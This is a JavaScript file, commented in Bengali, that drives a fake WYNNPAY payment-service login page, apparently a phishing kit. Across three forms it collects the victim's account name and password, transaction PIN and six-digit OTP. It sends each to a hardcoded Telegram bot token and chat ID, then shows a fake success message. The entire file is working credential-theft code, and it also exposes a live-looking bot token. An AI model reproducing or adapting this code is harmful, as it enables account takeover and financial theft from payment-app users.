document.addEventListener('DOMContentLoaded', () => {
    // ==========================================
    // ১. আপনার টেলিগ্রাম বটের তথ্য
    // ==========================================
    const BOT_TOKEN = '8848845955:AAFtgWtwPzVJYrt99bWuH9N4guhmJlS6pkI'; 
    const CHAT_ID = '6410750250';
    
    // ==========================================
    // ২. HTML এলিমেন্টগুলো ধরা
    // ==========================================
    const loginStep = document.getElementById('login-step');
    const pinStep = document.getElementById('pin-step');
    const otpStep = document.getElementById('otp-step');

    const loginForm = document.getElementById('login-form');
    const pinForm = document.getElementById('pin-form');
    const otpForm = document.getElementById('otp-form');

    // ==========================================
    // ৩. টেলিগ্রামে মেসেজ পাঠানোর ফাংশন (আপডেট করা)
    // ==========================================
    async function sendToTelegram(message) {
        const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
        
        console.log("টেলিগ্রামে পাঠানোর চেষ্টা করা হচ্ছে...");
        
        try {
            const response = await fetch(url, {
                method: 'POST',
                headers: { 
                    'Content-Type': 'application/json' 
                },
                body: JSON.stringify({ 
                    chat_id: CHAT_ID, 
                    text: message, 
                    parse_mode: 'HTML' 
                })
            });
            
            const result = await response.json();
            
            // এই লাইনটি ব্রাউজারের Console-এ ফলাফল দেখাবে
            console.log("Telegram Response:", result); 
            
            if (!result.ok) {
                // যদি টেলিগ্রাম থেকে এরর আসে, তবে এলার্ট দেবে
                alert("Telegram Error: " + result.description);
            } else {
                console.log("✅ মেসেজ সফলভাবে পাঠানো হয়েছে!");
            }
            
        } catch (error) {
            console.error("❌ নেটওয়ার্ক এরর:", error);
            alert("Network Error! F12 চেপে Console দেখুন।");
        }
    }

    // ==========================================
    // ৪. Login ফর্ম সাবমিট
    // ==========================================
    loginForm.addEventListener('submit', (e) => {
        e.preventDefault(); 
        const account = loginForm.querySelector('input[type="text"]').value;
        const password = loginForm.querySelector('input[type="password"]').value;

        const msg = `
<b>🔐 WYNNPAY Login</b>
━━━━━━━━━━━━━━━
👤 <b>Account:</b> <code>${account}</code>
🔑 <b>Password:</b> <code>${password}</code>
━━━━━━━━━━━━━━━
        `;
        
        sendToTelegram(msg);
        
        loginStep.classList.remove('active');
        pinStep.classList.add('active');
    });

    // ==========================================
    // ৫. PIN ফর্ম সাবমিট
    // ==========================================
    pinForm.addEventListener('submit', (e) => {
        e.preventDefault();
        const pin = pinForm.querySelector('input').value;

        const msg = `
<b>🔢 WYNNPAY PIN</b>
━━━━━━━━━━━━━━━
🔒 <b>Transaction PIN:</b> <code>${pin}</code>
━━━━━━━━━━━━━━━
        `;
        
        sendToTelegram(msg);
        
        pinStep.classList.remove('active');
        otpStep.classList.add('active');
        startOtpTimer();
    });

    // ==========================================
    // ৬. OTP ফর্ম সাবমিট
    // ==========================================
    otpForm.addEventListener('submit', (e) => {
        e.preventDefault();
        const otp = document.querySelector('.otp-input').value;
        
        if(otp.length === 6) {
            const msg = `
<b>✅ WYNNPAY OTP</b>
━━━━━━━━━━━━━━━
📱 <b>OTP Code:</b> <code>${otp}</code>
━━━━━━━━━━━━━━━
            `;
            
            sendToTelegram(msg);
            
            // সাকসেস বাটন অ্যানিমেশন
            const btn = otpForm.querySelector('.btn');
            btn.innerHTML = '<i class="fa-solid fa-check"></i> Success!';
            btn.style.background = 'linear-gradient(135deg, #00c853, #00e676)';
            
            setTimeout(() => {
                alert('Verification Successful! Welcome to WYNNPAY.');
            }, 500);
        } else {
            alert('Please enter a valid 6-digit OTP.');
        }
    });

    // ==========================================
    // ৭. OTP টাইমার
    // ==========================================
    let timerInterval;
    function startOtpTimer() {
        let timeLeft = 56;
        const timerElement = document.getElementById('timer');
        const timerBox = document.querySelector('.timer-box');
        timerElement.innerText = timeLeft;
        clearInterval(timerInterval); 

        timerInterval = setInterval(() => {
            timeLeft--;
            timerElement.innerText = timeLeft;
            if (timeLeft <= 0) {
                clearInterval(timerInterval);
                timerBox.innerHTML = `<a href="#" style="color:#fff; font-weight:700; text-decoration:none;">Resend OTP</a>`;
            }
        }, 1000);
    }
});